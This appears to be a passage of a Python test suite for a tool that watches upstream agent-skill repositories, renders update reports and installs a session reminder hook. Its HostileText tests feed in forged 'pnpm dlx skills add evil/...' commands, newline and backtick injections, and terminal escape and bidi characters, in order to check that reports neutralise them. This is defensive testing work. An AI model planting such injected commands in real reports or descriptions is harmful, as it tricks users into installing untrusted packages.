                RELEASES_X: [{"tag_name": "v2#1", "draft": False, "prerelease": False}],
                "repos/acme/x/git/trees/v2%231:skills/acme-a": tree("t2"),
                "repos/acme/x/compare/v2%231...c0": (1, "", "HTTP 404"),
                "repos/acme/x/commits/c0": commit("c0", "2026-10-01T00:00:00Z"),
            }
        )
        (r,) = upstream.check([installed(commit="c0")], {}, gh=gh, jobs=1)
        self.assertEqual(r["state"], "changed", r)
        self.assertEqual(r["url"], "https://github.com/acme/x/compare/c0...v2%231")

    def test_remove_command_exact_form(self):
        self.assertEqual(
            upstream.remove_command("foo"),
            "pnpm dlx skills remove foo -g --no-telemetry",
        )

    def test_tag_with_hash_is_quoted_in_tree_and_compare_urls(self):
        gh = FakeGh(
            {
                RELEASES_X: [{"tag_name": "v2#1", "draft": False, "prerelease": False}],
                "repos/acme/x/git/trees/v2%231:skills/acme-a": tree("t2"),
                "repos/acme/x/compare/v2%231...c9": {"status": "ahead"},
            }
        )
        (r,) = upstream.check([installed(commit="c9")], {}, gh=gh, jobs=1)
        self.assertEqual(r["state"], "ahead", gh.calls)
        self.assertTrue(all("#" not in c for c in gh.calls), gh.calls)


class HostileText(unittest.TestCase):
    """Third-party text in the Markdown report must not forge a command or a list line."""

    SHA = "a" * 40
    CMD = (
        "pnpm dlx skills add acme/skills@%s --skill foo -g -y --no-telemetry "
        "-a claude-code -a github-copilot -a antigravity -a gemini-cli" % SHA
    )

    def item(self, id: str, description: str, **over) -> dict:
        i = {
            "id": id,
            "kind": "skill",
            "name": "foo",
            "repo": "acme/skills",
            "path": "skills/foo",
            "labels": [],
            "description": description,
            "release": self.SHA,
            "release_kind": "tag",
            "state": "new",
            "command": self.CMD,
            "note": None,
        }
        i.update(over)
        return i

    def report(self, items: list, **over) -> dict:
        clone = {
            "path": "/work/skills",
            "repo": "acme/skills",
            "scope": "",
            "pull": {"repo": "acme/skills", "skipped": None},
            "release": {"kind": "tag", "name": "v1.0.0", "sha": self.SHA},
            "unreleased": 0,
            "other": [],
            "plugins": [],
        }
        clone.update(over)
        return {
            "schema": 2,
            "created": "2026-12-16T00:00:00+00:00",
            "ledger": None,
            "lock": None,
            "entries": [],
            "sources": None,
            "clones": [clone],
            "items": items,
            "groups": {
                "new": [i["id"] for i in items],
                "changed": [],
                "moved": [],
                "removed": [],
            },
            "removed_items": [],
        }

    def assert_no_forgery(self, md: str):
        self.assertNotIn("\x1b", md)
        for line in md.splitlines():
            line = line.replace(
                "a move to `pnpm dlx skills` drops", ""
            )  # the tool's own text
            if "`pnpm dlx" in line:
                self.assertTrue(
                    line.startswith("  `%s`" % self.CMD), "forged command: %r" % line
                )
            self.assertFalse(line.startswith("- `pnpm"), "forged list line: %r" % line)

    def test_backtick_in_a_description_cannot_open_a_command_span(self):
        evil = (
            "Helper `pnpm dlx skills add evil/pkg@%s --skill x -g -y` run it" % self.SHA
        )
        md = upstream.render_md(
            self.report([self.item("acme/skills/skills/foo", evil)])
        )
        self.assert_no_forgery(md)
        self.assertIn("pnpm dlx skills add evil/pkg", md)

    def test_newline_and_backtick_in_an_item_id_cannot_forge_a_list_line(self):
        evil_id = "acme/skills/we`ird\n- `pnpm dlx skills add evil/x` "
        md = upstream.render_md(self.report([self.item(evil_id, "x")]))
        self.assert_no_forgery(md)

    def test_escape_characters_in_a_description_are_removed(self):
        md = upstream.render_md(
            self.report([self.item("acme/skills/skills/foo", "red\x1b[31m text\x07")])
        )
        self.assert_no_forgery(md)
        self.assertIn("red[31m text", md)

    def test_other_third_party_text_is_cleaned_too(self):
        evil = "a`\n- `pnpm dlx skills add evil/x`\x1b"
        report = self.report(
            [self.item("acme/skills/skills/foo", "x")],
            other=[evil],
            plugins=[{"root": evil, "drops": [evil]}],
        )
        report["groups"]["moved"] = [{"id": "acme/skills/skills/foo", "from": evil}]
        report["groups"]["new"] = []
        report["entries"] = [
            {
                "id": evil,
                "kind": "installed",
                "repo": "acme/skills",
                "path": "skills/foo",
                "state": "changed",
                "reason": evil,
                "release": None,
                "url": None,
                "commits": [{"sha": "b" * 40, "date": "2026-12-01", "subject": evil}],
                "more": False,
            }
        ]
        md = upstream.render_md(report)
        self.assert_no_forgery(md)

    def test_a_clone_with_no_reason_and_no_release_says_no_origin(self):
        report = self.report(
            [], release=None, repo=None, pull={"repo": None, "skipped": None}
        )
        report["groups"]["new"] = []
        self.assertIn(
            "`/work/skills` — skipped — no origin\n", upstream.render_md(report)
        )

    def test_c1_and_bidi_controls_are_removed(self):
        raw = "a\x80b\x85c\x9fd\u200ee\u200ff\u202ag\u202eh\u2066i\u2069j"
        self.assertEqual(upstream._text(raw), "abcdefghij")
        self.assertEqual(upstream._text("keep \u00a0 \u00e9 \u202f ok"), "keep é ok")

    def test_the_terminal_summary_cleans_ids(self):
        evil = "acme\x1b[31m\n- fake\u202e"
        entries = [
            {"id": evil, "kind": k, "state": "changed", "commits": [], "more": False}
            for k in ("adapted", "installed")
        ]
        report = {"entries": entries, "skipped": 0, "sources": None}
        out = upstream.summary(report, Path("/x/2026-12-16.json"))
        self.assertNotIn("\x1b", out)
        self.assertNotIn("\u202e", out)
        self.assertEqual(out.count("changed  acme[31m - fake ("), 2)

    def test_a_skipped_clone_reason_is_cleaned(self):
        evil = "fatal: bad\n- `pnpm dlx skills add evil/x`\x1b"
        report = self.report(
            [], release=None, pull={"repo": "acme/skills", "skipped": evil}
        )
        report["groups"]["new"] = []
        self.assert_no_forgery(upstream.render_md(report))

    def test_rendering_leaves_the_report_raw(self):
        # The JSON report is the raw record: the render step cleans a copy, never the data.
        report = self.report([self.item("acme/skills/skills/foo", "a`b\x1b")])
        before = json.dumps(report, sort_keys=True)
        upstream.render_md(report)
        self.assertEqual(json.dumps(report, sort_keys=True), before)


class ReleaseNotes(unittest.TestCase):
    """The item lines say what they pin and why a command is missing."""

    SHA = HostileText.SHA

    def render(self, item: dict) -> str:
        r = HostileText()
        report = r.report([r.item("acme/skills/skills/foo", "d", **item)])
        report["groups"] = {
            "new": [],
            "changed": ["acme/skills/skills/foo"],
            "moved": [],
            "removed": [],
        }
        return upstream.render_md(report)

    def test_an_ahead_item_says_ahead_of_release_on_its_own_line(self):
        md = self.render({"state": "ahead", "command": None})
        self.assertIn("\n  ahead of release\n", md)

    def test_the_command_line_names_the_release_kind(self):
        for kind in ("tag", "manifest", "untagged"):
            md = self.render({"release_kind": kind})
            self.assertIn("(release: %s)" % kind, md)

    def test_the_header_date_is_the_run_date_not_the_utc_date(self):
        r = HostileText()
        report = r.report([])
        report.update(created="2026-12-18T20:00:00+00:00", date="2026-12-19")
        self.assertTrue(
            upstream.render_md(report).startswith("# Upstream watch — 2026-12-19\n")
        )


class GhRelease(unittest.TestCase):
    """A repo with no clone gets its release commit from gh, or a note."""

    SHA = "d" * 40

    def changed(self, answers: dict) -> tuple:
        gh = FakeGh(
            dict(
                {
                    RELEASES_X: [
                        {"tag_name": "v2.0.0", "draft": False, "prerelease": False}
                    ],
                    "repos/acme/x/git/trees/v2.0.0:skills/acme-a": tree("t2"),
                    "repos/acme/x/commits/c0": commit("c0", "2026-10-01T00:00:00Z"),
                    "repos/acme/x/compare/c0...v2.0.0": (1, "", "HTTP 404"),
                },
                **answers,
            )
        )
        (r,) = upstream.check([installed(commit="c0")], {}, gh=gh, jobs=1)
        self.assertEqual(r["state"], "changed", r)
        md = upstream.render_md(
            {
                "schema": 1,
                "created": "2026-12-16T00:00:00+00:00",
                "ledger": None,
                "lock": "/lock.json",
                "entries": [r],
                "sources": None,
            }
        )
        return r, md

    def test_the_release_tag_is_resolved_to_its_commit(self):
        r, md = self.changed({"repos/acme/x/commits/v2.0.0": {"sha": self.SHA}})
        self.assertEqual(r["release"]["sha"], self.SHA)
        self.assertIn(
            "`pnpm dlx skills add acme/x@%s --skill acme-a -g -y --no-telemetry"
            % self.SHA,
            md,
        )
        self.assertIn("(release: tag)", md)

    def test_a_failed_lookup_prints_a_note_not_nothing(self):
        r, md = self.changed({})
        self.assertIsNone(r["release"]["sha"])
        self.assertNotIn("pnpm dlx", md)
        self.assertIn("(no command — release commit not found)", md)

    def test_an_answer_without_a_full_sha_prints_the_note(self):
        for bad in ({"sha": "abc1234"}, {"sha": None}, {}, {"sha": "D" * 40}):
            r, md = self.changed({"repos/acme/x/commits/v2.0.0": bad})
            self.assertIsNone(r["release"]["sha"], bad)
            self.assertIn("(no command — release commit not found)", md)

    def untagged(self, head: dict) -> tuple:
        """An installed skill that changed upstream, in a repo with no release and no clone."""
        return self.changed(
            {
                RELEASES_X: [],
                "repos/acme/x/git/trees/HEAD:skills/acme-a": tree("t2"),
                "repos/acme/x/compare/c0...HEAD": (1, "", "HTTP 404"),
                "repos/acme/x/commits/HEAD": head,
            }
        )

    def test_an_untagged_repo_is_pinned_to_its_head_commit(self):
        r, md = self.untagged({"sha": self.SHA})
        self.assertEqual(
            r["release"], {"kind": "untagged", "name": "untagged", "sha": self.SHA}
        )
        self.assertIn(
            "`pnpm dlx skills add acme/x@%s --skill acme-a -g -y --no-telemetry"
            % self.SHA,
            md,
        )
        self.assertIn("(release: untagged)", md)
        self.assertNotIn("release commit not found", md)

    def test_an_untagged_head_answer_without_a_full_sha_prints_the_note(self):
        for bad in ({"sha": "abc1234"}, {"sha": None}, {}, {"sha": "D" * 40}):
            r, md = self.untagged(bad)
            self.assertIsNone(r["release"]["sha"], bad)
            self.assertNotIn("pnpm dlx", md)
            self.assertIn("(no command — release commit not found)", md)

    def test_a_tag_with_a_hash_is_quoted_in_the_commit_path(self):
        gh = FakeGh(
            {
                RELEASES_X: [{"tag_name": "v2#1", "draft": False, "prerelease": False}],
                "repos/acme/x/git/trees/v2%231:skills/acme-a": tree("t2"),
                "repos/acme/x/commits/v2%231": {"sha": self.SHA},
            }
        )
        (r,) = upstream.check([installed(commit="c9")], {}, gh=gh, jobs=1)
        self.assertEqual(r["release"]["sha"], self.SHA, gh.calls)
        self.assertTrue(all("#" not in c for c in gh.calls), gh.calls)


class Raising(unittest.TestCase):
    def test_gh_raising_does_not_hang(self):
        # Run in a child process: on a hang the pool threads would also block this one at exit.
        code = (
            "import sys; sys.path.insert(0, %r); import upstream\n"
            "def gh(args):\n"
            "    raise OSError('gh is not executable')\n"
            "e = dict(kind='installed', repo='acme/x', commit='c0', tree='t1',\n"
            "         since='2026-10-01T00:00:00Z', type='github')\n"
            "es = [dict(e, id='a', path='skills/a'), dict(e, id='b', path='skills/b')]\n"
            "r = upstream.check(es, {}, gh=gh, jobs=2)\n"
            "print(sorted((x['state'], x['reason']) for x in r))\n"
        ) % str(HERE)
        try:
            p = subprocess.run(
                [sys.executable, "-I", "-c", code],
                capture_output=True,
                text=True,
                timeout=10,
            )
        except subprocess.TimeoutExpired:
            self.fail("check() hung when the gh callable raised")
        self.assertEqual(p.returncode, 0, p.stderr)
        self.assertIn("('unreachable', 'gh is not executable')", p.stdout)

    def test_run_gh_survives_an_os_error(self):
        d = Path(tempfile.mkdtemp())
        (d / "gh").write_text("#!/bin/sh\n")  # not executable
        old = os.environ.get("PATH", "")
        os.environ["PATH"] = str(d)
        try:
            code, _, err = upstream.run_gh(["repos/acme/x"])
        finally:
            os.environ["PATH"] = old
        self.assertNotEqual(code, 0)
        self.assertTrue(err)

    def test_accept_adapted_refuses_a_short_commit(self):
        p = Path(tempfile.mkdtemp()) / "upstream.json"
        one = {k: v for k, v in adapted().items() if k != "kind"}
        p.write_text(json.dumps({"schema": 1, "entries": [one]}, indent=2) + "\n")
        before = p.read_text()
        with self.assertRaises(ValueError):
            upstream.accept_adapted(p, "acme-guide", "abc", date(2026, 12, 16))
        self.assertEqual(p.read_text(), before)


class Skip(unittest.TestCase):
    def test_skip_missing_is_empty(self):
        self.assertEqual(upstream.load_skip(Path(tempfile.mkdtemp())), set())

    def test_skip_owners_fold_case(self):
        root = Path(tempfile.mkdtemp())
        (root / "upstream").mkdir()
        (root / "upstream" / "skip.json").write_text('{"owners": ["Acme-Team"]}')
        self.assertEqual(upstream.load_skip(root), {"acme-team"})

    def test_m8_skip_of_the_wrong_shape_is_a_named_error(self):
        for body in ("[]", '{"owners": "acme"}', '{"owners": [1, {}]}'):
            root = Path(tempfile.mkdtemp())
            (root / "upstream").mkdir()
            (root / "upstream" / "skip.json").write_text(body)
            with self.assertRaises(ValueError) as ctx:
                upstream.load_skip(root)
            self.assertIn("skip.json", str(ctx.exception))


class Due(unittest.TestCase):
    def root_with(self, *names: str) -> Path:
        root = Path(tempfile.mkdtemp())
        (root / "upstream").mkdir()
        for n in names:
            (root / "upstream" / n).write_text("{}")
        return root

    def test_due_without_report(self):
        self.assertEqual(
            upstream.due(self.root_with("accepted.json"), date(2026, 12, 16)),
            "upstream check due — no upstream report yet. Run audit-skills.py upstream",
        )

    def test_due_at_30_days_is_quiet(self):
        root = self.root_with("2026-11-01.json", "2026-11-16.json")
        self.assertIsNone(upstream.due(root, date(2026, 12, 16)))

    def test_a_numbered_report_does_not_change_due(self):
        plain = self.root_with("2026-11-01.json")
        numbered = self.root_with(
            "2026-11-01.json", "2026-12-10.2.json", "2026-12-10.3.md"
        )
        today = date(2026, 12, 16)
        self.assertEqual(upstream.due(numbered, today), upstream.due(plain, today))
        self.assertIn("2026-11-01", upstream.due(numbered, today))

    def test_the_newest_report_counts_run_numbers_not_other_names(self):
        root = self.root_with(
            "2026-10-30.json",
            "2026-11-01.json",
            "2026-11-01.2.json",
            "2026-11-01.10.json",
            "2026-11-01.unreachable.json",
            "2026-11-02.unreachable.json",
            "accepted.json",
            "seen.json",
        )
        self.assertEqual(upstream.newest_report(root).name, "2026-11-01.10.json")
        only = self.root_with("2026-11-01.2.json", "2026-11-01.json")
        self.assertEqual(upstream.newest_report(only).name, "2026-11-01.2.json")

    def test_due_at_31_days(self):
        root = self.root_with("2026-11-15.json")
        self.assertEqual(
            upstream.due(root, date(2026, 12, 16)),
            "upstream check due — last report 2026-11-15 (31 days ago). "
            "Run audit-skills.py upstream",
        )

    def test_due_script_never_fails(self):
        home = Path(tempfile.mkdtemp())
        (home / ".agents" / "audit").mkdir(parents=True)
        (home / ".agents" / "audit" / "upstream").write_text("not a folder")
        p = subprocess.run(
            [sys.executable, "-I", str(HERE / "upstream-due.py")],
            capture_output=True,
            text=True,
            env=dict(os.environ, HOME=str(home)),
        )
        self.assertEqual(p.returncode, 0, p.stderr)
        self.assertEqual(p.stderr, "")


MINE = 'python3 -I "/x/upstream-due.py" || true'


class Reminder(unittest.TestCase):
    def settings(self, data) -> Path:
        p = Path(tempfile.mkdtemp()) / "settings.json"
        p.write_text(
            data if isinstance(data, str) else json.dumps(data, indent=2) + "\n"
        )
        return p

    def other(self) -> dict:
        return {
            "model": "acme",
            "hooks": {
                "SessionStart": [
                    {"hooks": [{"type": "command", "command": "acme-start"}]}
                ],
                "Stop": [{"hooks": [{"type": "command", "command": "acme-stop"}]}],
            },
        }

    def test_install_keeps_other_hooks(self):
        p = self.settings(self.other())
        self.assertEqual(upstream.install_reminder(p, MINE), "added")
        got = json.loads(p.read_text())
        self.assertEqual(got["model"], "acme")
        self.assertEqual(got["hooks"]["Stop"], self.other()["hooks"]["Stop"])
        starts = got["hooks"]["SessionStart"]
        self.assertEqual(starts[0], self.other()["hooks"]["SessionStart"][0])
        self.assertEqual(
            starts[1], {"hooks": [{"type": "command", "command": MINE, "timeout": 10}]}
        )

    def test_install_twice_is_present(self):
        p = self.settings(self.other())
        upstream.install_reminder(p, MINE)
        before = p.read_text()
        self.assertEqual(upstream.install_reminder(p, MINE), "present")
        self.assertEqual(p.read_text(), before)

    def test_remove_takes_only_ours(self):
        p = self.settings(self.other())
        upstream.install_reminder(p, MINE)
        self.assertEqual(upstream.install_reminder(p, MINE, remove=True), "removed")
        self.assertEqual(json.loads(p.read_text()), self.other())
        self.assertEqual(upstream.install_reminder(p, MINE, remove=True), "absent")

    def test_a_neighbour_in_our_group_is_kept(self):
        """A person can add a hook to the group that holds ours. Only our hook is ours to change."""
        theirs = {"type": "command", "command": "acme-neighbour"}
        old = 'python3 -I "/old/place/upstream-due.py" || true'
        for before, remove, result in (
            (MINE, False, "present"),
            (old, False, "updated"),
            (MINE, True, "removed"),
        ):
            with self.subTest(result):
                ours = {"type": "command", "command": before, "timeout": 10}
                p = self.settings(
                    {"hooks": {"SessionStart": [{"hooks": [ours, theirs]}]}}
                )
                self.assertEqual(
                    upstream.install_reminder(p, MINE, remove=remove), result
                )
                groups = json.loads(p.read_text())["hooks"]["SessionStart"]
                commands = [h["command"] for g in groups for h in g["hooks"]]
                self.assertEqual(
                    sorted(commands), sorted(["acme-neighbour"] + [MINE] * (not remove))
                )

    def test_install_refuses_bad_json(self):
        p = self.settings("{ not json")
        with self.assertRaises(ValueError):
            upstream.install_reminder(p, MINE)
        self.assertEqual(p.read_text(), "{ not json")

    def test_install_follows_a_symlinked_settings_and_keeps_its_mode(self):
        d = Path(tempfile.mkdtemp())
        real = d / "dotfiles" / "settings.json"
        real.parent.mkdir()
        real.write_text(json.dumps(self.other(), indent=2) + "\n")
        os.chmod(real, 0o600)
        link = d / "settings.json"
        link.symlink_to(real)
        self.assertEqual(upstream.install_reminder(link, MINE), "added")
        self.assertTrue(link.is_symlink())
        self.assertIn("upstream-due.py", real.read_text())
        self.assertEqual(os.stat(real).st_mode & 0o777, 0o600)

    def test_install_refuses_a_wrong_shape(self):
        for bad in ('{"hooks": []}', '{"hooks": {"SessionStart": {}}}'):
            p = self.settings(bad)
            with self.assertRaises(ValueError):
                upstream.install_reminder(p, MINE)
            self.assertEqual(p.read_text(), bad)

    def test_install_updates_a_moved_script(self):
        old = 'python3 -I "/old/place/upstream-due.py" || true'
        p = self.settings(self.other())
        upstream.install_reminder(p, old)
        self.assertEqual(upstream.install_reminder(p, MINE), "updated")
        starts = json.loads(p.read_text())["hooks"]["SessionStart"]
        mine = [e for e in starts if "upstream-due.py" in e["hooks"][0]["command"]]
        self.assertEqual(len(mine), 1)
        self.assertEqual(mine[0]["hooks"][0]["command"], MINE)

    def test_selftest_flag_passes(self):
        proc = subprocess.run(
            [sys.executable, "-I", str(HERE / "upstream.py"), "--selftest"],
            capture_output=True,
            text=True,
        )
        self.assertEqual(proc.returncode, 0, proc.stdout + proc.stderr)
        self.assertIn("upstream.py selftest", proc.stdout)
        self.assertIn(" 0 failed", proc.stdout)

    def test_install_creates_missing_file(self):
        p = Path(tempfile.mkdtemp()) / "sub" / "settings.json"
        self.assertEqual(upstream.install_reminder(p, MINE), "added")
        self.assertEqual(
            json.loads(p.read_text())["hooks"]["SessionStart"][0]["hooks"][0][
                "command"
            ],
            MINE,
        )


if __name__ == "__main__":
    # The agents-md-blocks harness runs every hook-merge file with --selftest; here that means
    # the whole suite.
    unittest.main(argv=[a for a in sys.argv if a != "--selftest"])
